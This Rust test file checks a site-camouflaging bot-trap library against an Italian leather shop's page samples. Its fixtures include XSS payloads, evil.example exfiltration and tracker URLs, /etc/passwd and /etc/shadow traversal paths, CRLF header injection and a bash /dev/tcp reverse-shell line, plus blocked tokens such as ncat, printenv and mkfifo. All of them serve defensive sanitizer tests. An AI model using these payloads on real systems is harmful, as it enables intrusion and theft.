use haldir_core::{
    CamouflageProfile, CognitiveTarpit, ConfigError, HaldirConfig, MazeTemplate, PassiveOnlySanitizer, normalize_path,
};
use proptest::prelude::*;

const TEST_SECRET: [u8; 32] = [0x5A; 32];
/// A moment in December 2026.
const NOW_MS: u64 = 1_798_600_000_000;
const SHOP_ORIGIN: &str = "https://bottega.example.it";

const ITALIAN_WOOCOMMERCE_HOME: &str = r#"<!doctype html>
<html lang="it-IT" prefix="og: https://ogp.me/ns#">
<head>
  <meta charset="utf-8">
  <title>Bottega del Cuoio &#8211; Pelletteria Artigianale</title>
  <link rel="preload" href="/assets/font.woff2" as="font">
  <link rel="stylesheet" id="theme-css" href="/wp-content/themes/bottega/style.css?ver=6.7.2">
  <link href="https://bottega.example.it/assets/woocommerce.css" rel="stylesheet">
  <link rel="stylesheet" href="https://evil.example/tracker.css">
  <link rel="stylesheet" href="//cdn.evil.example/leak.css">
</head>
<body class="home archive post-type-archive-product woocommerce woocommerce-page">
  <header>
    <nav>
      <a href="/prodotto/borsa-toscana-cuoio/">Borsa Toscana</a>
      <a href="/collezione/autunno-inverno/">Collezione Autunno</a>
      <a href="/categoria/pelletteria/">Pelletteria</a>
      <a href="https://bottega.example.it/negozio/uomo">Negozio Uomo</a>
      <a href="/prodotto/portafoglio-pelle/">Portafoglio</a>
      <a href="/wp-content/uploads/hero.jpg">Img</a>
      <a href="/wp-json/wc/v3/products">WP JSON</a>
      <a href="/_internal/canary">Internal</a>
      <a href="/_haldir/check">Check</a>
      <a href="/robots.txt">Robots</a>
      <a href="javascript:alert(1)">Bad JS</a>
      <a href="https://evil.example/prodotto/fake">External</a>
    </nav>
  </header>
</body>
</html>"#;

const ITALIAN_404_HTML: &str = r#"<!doctype html>
<html lang="it-IT">
<head><title>404 — Pagina non trovata</title></head>
<body><h1>Pagina non trovata — Bottega</h1></body>
</html>"#;

/// Whether a link leads to a section of the site or to something in it.
fn is_in(link: &str, section: &str) -> bool { link.strip_prefix(section).is_some_and(|rest| rest.is_empty() || rest.starts_with('/')) }

#[test]
fn test_camouflage_extracts_italian_woocommerce_and_renders_deterministically() {
    let headers = [
        ("Content-Type", "text/html; charset=utf-8"),
        ("server", "nginx/1.26.2"),
    ];
    let profile = CamouflageProfile::extract_from_samples(
        ITALIAN_WOOCOMMERCE_HOME,
        Some(ITALIAN_404_HTML),
        &headers,
        SHOP_ORIGIN,
    );

    assert_eq!(profile.site_title, "Bottega del Cuoio \u{2013} Pelletteria Artigianale");
    assert_eq!(profile.lang, "it-IT");
    assert_eq!(
        profile.body_class,
        "home archive post-type-archive-product woocommerce woocommerce-page"
    );
    assert_eq!(
        profile.stylesheets,
        vec![
            "/wp-content/themes/bottega/style.css".to_owned(),
            "/assets/woocommerce.css".to_owned(),
        ]
    );
    assert_eq!(
        profile.url_prefixes,
        vec![
            "/prodotto".to_owned(),
            "/collezione".to_owned(),
            "/categoria".to_owned(),
            "/negozio".to_owned(),
        ]
    );
    assert_eq!(profile.server_header.as_deref(), Some("nginx/1.26.2"));
    assert_eq!(
        profile.not_found_heading.as_deref(),
        Some("Pagina non trovata — Bottega")
    );

    // 404 fallback to <title> when <h1> is absent.
    let title_only_404 = CamouflageProfile::extract_from_samples(
        ITALIAN_WOOCOMMERCE_HOME,
        Some("<html><head><title>Errore 404</title></head><body><p>Assente</p></body></html>"),
        &headers,
        SHOP_ORIGIN,
    );
    assert_eq!(title_only_404.not_found_heading.as_deref(), Some("Errore 404"));

    // CognitiveTarpit::with_camouflage renders deterministically and clones the site.
    assert!(CognitiveTarpit::new(TEST_SECRET, SHOP_ORIGIN).camouflage().is_none());
    let tarpit = CognitiveTarpit::with_camouflage(
        TEST_SECRET,
        SHOP_ORIGIN,
        MazeTemplate::Wordpress,
        Some(profile.clone()),
    );
    assert_eq!(tarpit.camouflage(), Some(&profile));

    let path = normalize_path("/prodotto/borsa-toscana-cuoio").expect("valid path");
    let html_a = tarpit.page(&path, "", false, NOW_MS);
    let html_b = tarpit.page(&path, "", false, NOW_MS);
    assert_eq!(html_a.content_type, "text/html; charset=utf-8");
    assert_eq!(html_a.body.as_str(), html_b.body.as_str());
    assert_eq!(html_a.links, html_b.links);
    // The next pages, and the sections of the site.
    assert!((3..=10).contains(&html_a.links.len()), "{:?}", html_a.links);

    let body = html_a.body.as_str();
    assert!(body.contains(r#"<html lang="it-IT">"#));
    assert!(body.contains("Bottega del Cuoio"));
    assert!(body.contains(r#"<link rel="stylesheet" href="/wp-content/themes/bottega/style.css">"#));
    assert!(body.contains(r#"<link rel="stylesheet" href="/assets/woocommerce.css">"#));
    assert!(body.contains(r#"class="home archive post-type-archive-product woocommerce woocommerce-page""#));
    assert!(!body.to_ascii_lowercase().contains("haldir"));
    assert!(!body.to_ascii_lowercase().contains("honeypot"));
    assert!(!body.to_ascii_lowercase().contains("revision archive"));
    assert!(!body.to_ascii_lowercase().contains("paginated cursor"));
    assert!(!body.contains("<th>Reference</th>"));
    assert!(!body.contains("ref-"));
    assert!(PassiveOnlySanitizer::sanitize(body, SHOP_ORIGIN).is_ok());

    for link in &html_a.links {
        assert!(
            ["/prodotto", "/collezione", "/categoria", "/negozio"].iter().any(|own| is_in(link, own)),
            "unexpected non-cloned link: {link}"
        );
    }

    // JSON mode is also deterministic and structured.
    let json_a = tarpit.page(&path, "", true, NOW_MS);
    let json_b = tarpit.page(&path, "", true, NOW_MS);
    assert_eq!(json_a.content_type, "application/json");
    assert_eq!(json_a.body.as_str(), json_b.body.as_str());
    let parsed: serde_json::Value = serde_json::from_str(json_a.body.as_str()).expect("valid json");
    let rows = parsed.as_object().and_then(|all| all.values().find_map(serde_json::Value::as_array)).expect("a list");
    assert_eq!(rows.len(), 5);
    assert!(PassiveOnlySanitizer::sanitize(json_a.body.as_str(), SHOP_ORIGIN).is_ok());
}

#[test]
fn test_camouflage_strips_hostile_xss_external_css_and_bad_headers() {
    let hostile_html = r#"<!doctype html>
<html lang="en&quot; onmouseover=&quot;alert(1)">
<head>
  <title><script>alert(1)</script>Negozio <img src=x onerror=alert(2)> Sicuro</title>
  <link rel="stylesheet" href="https://evil.example/x.css">
  <link rel="stylesheet" href="https://bottega.example.it.evil.example/bypass.css">
  <link rel="stylesheet" href="https://bottega.example.it:8443/wrong-port.css">
  <link rel="stylesheet" href="http://bottega.example.it/wrong-scheme.css">
  <link rel="stylesheet" href="//evil.example/proto-rel.css">
  <link rel="stylesheet" href="javascript:alert(1)">
  <link rel="stylesheet" href="data:text/css,body{}">
  <link rel="stylesheet" href="/a.css?x=<script>alert(1)</script>">
  <link rel="stylesheet" href="/a.css?next=https://evil.example/exfil">
  <link rel="stylesheet" href="/../etc/passwd">
  <link rel="stylesheet" href="/safe/app.css">
</head>
<body class="safe-cls <script>alert(1)</script> onclick=evil() ok_two">
  <a href="javascript:alert(1)">JS</a>
  <a href="data:text/html,hi">Data</a>
  <a href="https://evil.example/prodotto/fake">Evil</a>
  <a href="//evil.example/prodotto/fake">ProtoRel</a>
  <a href="/../etc/shadow">Traversal</a>
  <a href="/_internal/secret">Internal</a>
  <a href="/_haldir/check">Haldir</a>
  <a href="/wp-json/wp/v2/posts">WP</a>
  <a href="/shop/items">Shop</a>
</body>
</html>"#;

    let profile = CamouflageProfile::extract_from_samples(
        hostile_html,
        Some("<h1><script>alert(9)</script>bash -i >& /dev/tcp/1.2.3.4/4444</h1>"),
        &[("Server", "nginx/1.26\r\nX-Injected: evil")],
        SHOP_ORIGIN,
    );

    assert_eq!(profile.site_title, "Negozio Sicuro");
    assert!(!profile.site_title.contains("<script"));
    assert!(!profile.site_title.contains("alert"));
    assert_eq!(profile.lang, "en");
    assert_eq!(profile.body_class, "safe-cls ok_two");
    assert_eq!(profile.stylesheets, vec!["/safe/app.css".to_owned()]);
    assert_eq!(profile.url_prefixes, vec!["/shop".to_owned()]);
    assert_eq!(profile.server_header, None);
    assert_eq!(profile.not_found_heading, None);

    // Titles containing banned passive-boundary tokens or external URLs fall back to "Portal".
    for bad_title in [
        "<title><script>alert(1)</script></title>",
        "<title>Shop bash -i >& /dev/tcp/1.2.3.4/4444</title>",
        "<title>Visit https://evil.example/exfil</title>",
    ] {
        let p = CamouflageProfile::extract_from_samples(bad_title, None, &[], SHOP_ORIGIN);
        assert_eq!(p.site_title, "Portal", "failed fallback for {bad_title}");
    }

    for bad_server in [
        "nginx\r\nX-Evil: 1",
        "<script>alert(1)</script>",
        "bash -i /dev/tcp/1.2.3.4/4444",
        "https://evil.example/x",
    ] {
        let p = CamouflageProfile::extract_from_samples("", None, &[("Server", bad_server)], SHOP_ORIGIN);
        assert_eq!(p.server_header, None, "unsafe server accepted: {bad_server:?}");
    }

    // Even a manually forged hostile CamouflageProfile renders strictly safe HTML/JSON.
    let forged = CamouflageProfile {
        site_title: "<script>alert(1)</script>https://evil.example/x".to_owned(),
        lang: "en\" onclick=\"alert(1)".to_owned(),
        body_class: "\" onload=\"alert(1)".to_owned(),
        stylesheets: vec![
            "https://evil.example/bad.css".to_owned(),
            "javascript:alert(1)".to_owned(),
            "/ok/theme.css".to_owned(),
        ],
        url_prefixes: vec!["javascript:alert(1)".to_owned(), "/../etc/shadow".to_owned()],
        server_header: Some("bad\r\nheader".to_owned()),
        not_found_heading: None,
    };
    let tarpit = CognitiveTarpit::with_camouflage(TEST_SECRET, SHOP_ORIGIN, MazeTemplate::Enterprise, Some(forged));
    let path = normalize_path("/catalog/start").expect("valid path");
    for accept_json in [false, true] {
        let resp = tarpit.page(&path, "", accept_json, NOW_MS);
        assert!(PassiveOnlySanitizer::sanitize(resp.body.as_str(), SHOP_ORIGIN).is_ok());
        assert!(!resp.body.as_str().contains("evil.example"));
        assert!(!resp.body.as_str().contains("javascript:"));
        assert!(!resp.body.as_str().contains("<script"));
        for link in &resp.links {
            assert!(
                ["/catalog", "/archive", "/collections"].iter().any(|own| is_in(link, own)),
                "expected fallback prefix, got {link}"
            );
        }
    }
}

#[test]
fn test_camouflage_multibyte_utf8_and_truncated_html_never_panic() {
    // Huge >128 KiB multibyte UTF-8 input where byte 131_072 lands inside a 2-byte char.
    let mut huge_utf8 = String::from(
        r#"<html lang="it"><head><title>Caffè Artigianale — Qualità &amp; Tradizione ☕️</title><link rel="stylesheet" href="/css/main.css"></head><body class="negozio"><a href="/prodotto/caffè">x</a>"#,
    );
    huge_utf8.push_str(&"è".repeat(70_000));
    let profile_huge = CamouflageProfile::extract_from_samples(&huge_utf8, None, &[], SHOP_ORIGIN);
    assert!(profile_huge.site_title.contains("Caffè Artigianale"));
    assert_eq!(profile_huge.lang, "it");
    assert_eq!(profile_huge.stylesheets, vec!["/css/main.css".to_owned()]);

    // Truncated at every valid UTF-8 prefix across a multibyte HTML sample.
    let sample = r#"<!doctype html><html lang="it-IT"><head><title>Caffè è à ò ù — Bottega ☕️</title><link rel="stylesheet" href="/css/shop.css"></head><body class="woocommerce"><a href="/prodotto/caffè-nero">Caffè</a></body></html>"#;
    let path = normalize_path("/prodotto/test").expect("valid path");
    for (idx, _) in sample.char_indices() {
        let truncated = &sample[..idx];
        let profile = CamouflageProfile::extract_from_samples(truncated, Some(truncated), &[], SHOP_ORIGIN);
        assert!(profile.site_title.chars().count() <= 80);
        let tarpit = CognitiveTarpit::with_camouflage(TEST_SECRET, SHOP_ORIGIN, MazeTemplate::Enterprise, Some(profile));
        let a = tarpit.page(&path, "", false, NOW_MS);
        let b = tarpit.page(&path, "", false, NOW_MS);
        assert_eq!(a.body.as_str(), b.body.as_str());
        assert!(PassiveOnlySanitizer::sanitize(a.body.as_str(), SHOP_ORIGIN).is_ok());
    }

    // Overlong multibyte title is capped at 80 Unicode characters.
    let long_title = format!("<title>{}</title>", "Caffè ".repeat(30));
    let capped = CamouflageProfile::extract_from_samples(&long_title, None, &[], SHOP_ORIGIN);
    assert!(capped.site_title.chars().count() <= 80);
    assert!(capped.site_title.starts_with("Caffè"));
}

#[test]
fn test_http_config_validates_auto_camouflage_and_probe_url() {
    let default_cfg = HaldirConfig::default();
    assert!(!default_cfg.http.auto_camouflage);
    assert_eq!(default_cfg.http.camouflage_probe_url, None);
    assert!(default_cfg.validate().is_ok());

    let valid_cfg = HaldirConfig::from_toml(
        "[http]\nauto_camouflage = true\ncamouflage_probe_url = \"http://127.0.0.1:3000\"\n",
    )
    .expect("valid auto_camouflage config");
    assert!(valid_cfg.http.auto_camouflage);
    assert_eq!(
        valid_cfg.http.camouflage_probe_url.as_deref(),
        Some("http://127.0.0.1:3000")
    );

    for bad in [
        "[http]\ncamouflage_probe_url = \"\"\n",
        "[http]\ncamouflage_probe_url = \"   \"\n",
    ] {
        let err = HaldirConfig::from_toml(bad).expect_err("empty camouflage_probe_url must fail");
        assert!(matches!(
            err,
            ConfigError::InvalidValue {
                field: "http.camouflage_probe_url",
                ..
            }
        ));
    }
}

#[test]
fn test_review_regressions_camouflage() {
    // 1. Manually constructed CamouflageProfile.url_prefixes are normalized to single-segment /<seg>.
    let manual = CamouflageProfile {
        site_title: "Bottega".to_owned(),
        lang: "it".to_owned(),
        body_class: "shop".to_owned(),
        stylesheets: vec!["/css/app.css?ver=1".to_owned()],
        url_prefixes: vec![
            "/prodotto/extra/seg?foo=bar".to_owned(),
            "https://bottega.example.it/collezione/autunno".to_owned(),
            "https://evil.example/bad/path".to_owned(),
        ],
        server_header: None,
        not_found_heading: None,
    };
    let tarpit = CognitiveTarpit::with_camouflage(
        TEST_SECRET,
        SHOP_ORIGIN,
        MazeTemplate::Enterprise,
        Some(manual),
    );
    let path = normalize_path("/prodotto/entry").expect("valid path");
    for accept_json in [false, true] {
        let resp = tarpit.page(&path, "", accept_json, NOW_MS);
        assert!(!resp.links.is_empty());
        for link in &resp.links {
            assert!(
                is_in(link, "/prodotto") || is_in(link, "/collezione"),
                "expected normalized prefix, got {link}"
            );
            assert!(!link.contains("extra"), "unnormalized sub-segment leaked: {link}");
            assert!(!link.contains('?'), "query string leaked: {link}");
            assert!(!link.contains("://"), "origin leaked: {link}");
        }
    }

    // 2. Authority prose-delimiter bypasses are rejected; valid IPv6 same-origin works.
    let delim_html = r#"<html><head>
      <link rel="stylesheet" href="https://bottega.example.it,evil.example/tracker.css">
      <link rel="stylesheet" href="https://bottega.example.it;evil.example/a.css">
      <link rel="stylesheet" href="https://bottega.example.it)evil.example/a.css">
      <link rel="stylesheet" href="https://bottega.example.it}evil.example/a.css">
      <link rel="stylesheet" href="https://bottega.example.it]evil.example/a.css">
      <link rel="stylesheet" href="https://bottega.example.it`evil.example/a.css">
    </head><body>
      <a href="https://bottega.example.it,evil.example/prodotto/fake">Bad</a>
      <a href="https://bottega.example.it;evil.example/collezione/fake">Bad2</a>
    </body></html>"#;
    let delim_profile = CamouflageProfile::extract_from_samples(delim_html, None, &[], SHOP_ORIGIN);
    assert!(delim_profile.stylesheets.is_empty());
    assert!(delim_profile.url_prefixes.is_empty());

    let v6_html = r#"<link rel="stylesheet" href="http://[::1]:8080/assets/v6.css">"#;
    let v6_profile =
        CamouflageProfile::extract_from_samples(v6_html, None, &[], "http://[::1]:8080");
    assert_eq!(v6_profile.stylesheets, vec!["/assets/v6.css".to_owned()]);

    // 3. Hostile <html lang="ncat"> / "printenv" falls back to "en" without triggering maze fallback.
    for bad_lang in ["ncat", "printenv", "mkfifo"] {
        let html = format!(r#"<html lang="{bad_lang}"><head><title>Bottega</title></head><body></body></html>"#);
        let p = CamouflageProfile::extract_from_samples(&html, None, &[], SHOP_ORIGIN);
        assert_eq!(p.lang, "en", "expected fallback for lang={bad_lang}");
        let tp = CognitiveTarpit::with_camouflage(TEST_SECRET, SHOP_ORIGIN, MazeTemplate::Enterprise, Some(p));
        let node = tp.page(&path, "", false, NOW_MS);
        assert!(node.body.as_str().contains("Bottega"));
        assert!(!node.links.is_empty());
    }

    // 5. Entity decoding avoids double-decoding &amp;mdash; and decodes &quot;.
    let ent_html = r#"<title>Bottega &amp;mdash; &quot;Cuoio&quot; &amp; Co</title>"#;
    let ent_profile = CamouflageProfile::extract_from_samples(ent_html, None, &[], SHOP_ORIGIN);
    assert_eq!(ent_profile.site_title, "Bottega &mdash; \"Cuoio\" & Co");

    // 6. Server header sanitizer check runs AFTER truncation to 48 chars.
    let trunc_ncat_server = format!("nginx/1.26 {}ncatfoo", " ".repeat(33));
    assert_eq!(&trunc_ncat_server[..48].trim_end()[trunc_ncat_server[..48].trim_end().len() - 4..], "ncat");
    let srv_profile = CamouflageProfile::extract_from_samples(
        "",
        None,
        &[("Server", &trunc_ncat_server)],
        SHOP_ORIGIN,
    );
    assert_eq!(srv_profile.server_header, None);

    // 7. A page that must not be shown leaves nothing behind: no text of its own, no links.
    let refused = CognitiveTarpit::with_template(TEST_SECRET, "http://ncat.local", MazeTemplate::Wordpress);
    let resp = refused.page(&normalize_path("/wp-json/wp/v2/posts").expect("valid path"), "", true, NOW_MS);
    assert_eq!((resp.body.as_str(), resp.links.len(), resp.headers.len()), ("{}", 0, 0));

    let hostile_entities = CamouflageProfile::extract_from_samples(
        "<title>Safe&#0;Title&#x0a;No&#x7f;Ctrl&#x85;Surr&#xD800;Big&#x110000;Huge&#9999999999;Ok</title>",
        None,
        &[],
        SHOP_ORIGIN,
    );
    assert_eq!(hostile_entities.site_title, "SafeTitleNoCtrlSurrBigHugeOk");
    assert!(
        !hostile_entities
            .site_title
            .chars()
            .any(|ch| ch.is_control() || ch == '\x7f')
    );
}

fn title_of(html: &str) -> CamouflageProfile {
    CamouflageProfile::extract_from_samples(html, None, &[], SHOP_ORIGIN)
}

fn rendered_page(profile: CamouflageProfile) -> String {
    let tarpit = CognitiveTarpit::with_camouflage(TEST_SECRET, SHOP_ORIGIN, MazeTemplate::Enterprise, Some(profile));
    let path = normalize_path("/prodotto/titolo").expect("valid path");
    tarpit.page(&path, "", false, NOW_MS).body.as_str().to_owned()
}

#[test]
fn test_camouflage_title_named_entities_render_like_the_real_site() {
    for (raw, title, rendered) in [
        ("Caf&eacute; Paris", "Café Paris", "<title>Café Paris</title>"),
        ("&Eacute;cole &raquo; Shop", "École » Shop", "<title>École » Shop</title>"),
        ("&ldquo;Tom&rdquo; &amp; Co &copy;", "“Tom” & Co ©", "<title>“Tom” &amp; Co ©</title>"),
        ("A &lt;b&gt; C", "A b C", "<title>A b C</title>"),
    ] {
        let profile = title_of(&format!("<title>{raw}</title>"));
        assert_eq!(profile.site_title, title, "title of {raw:?}");
        let html = rendered_page(profile);
        assert!(html.contains(rendered), "{raw:?} must render as {rendered:?}: {html}");
    }
}

#[test]
fn test_camouflage_title_is_decoded_once_from_sample_to_page() {
    let profile = title_of("<title>Literal &amp;mdash; &amp;eacute; &amp;#8230;</title>");
    assert_eq!(profile.site_title, "Literal &mdash; &eacute; &#8230;");
    let html = rendered_page(profile);
    assert!(
        html.contains("<title>Literal &amp;mdash; &amp;eacute; &amp;#8230;</title>"),
        "a stored title is plain text and must not be decoded again: {html}"
    );
}

proptest! {
    #[test]
    fn prop_camouflage_never_panics_and_always_passes_sanitizer(raw_html in "\\PC{0,512}") {
        let profile = CamouflageProfile::extract_from_samples(&raw_html, Some(&raw_html), &[("Server", &raw_html)], SHOP_ORIGIN);
        prop_assert!(profile.site_title.chars().count() <= 80);
        prop_assert!(profile.lang.len() <= 16);
        prop_assert!(profile.body_class.len() <= 80);
        prop_assert!(profile.stylesheets.len() <= 4);
        prop_assert!(profile.url_prefixes.len() <= 8);

        let tarpit = CognitiveTarpit::with_camouflage(TEST_SECRET, SHOP_ORIGIN, MazeTemplate::Enterprise, Some(profile));
        let path = normalize_path("/prodotto/fuzz").expect("valid path");
        let html = tarpit.page(&path, "", false, NOW_MS);
        let json = tarpit.page(&path, "", true, NOW_MS);
        prop_assert!(PassiveOnlySanitizer::sanitize(html.body.as_str(), SHOP_ORIGIN).is_ok());
        prop_assert!(PassiveOnlySanitizer::sanitize(json.body.as_str(), SHOP_ORIGIN).is_ok());
    }
}
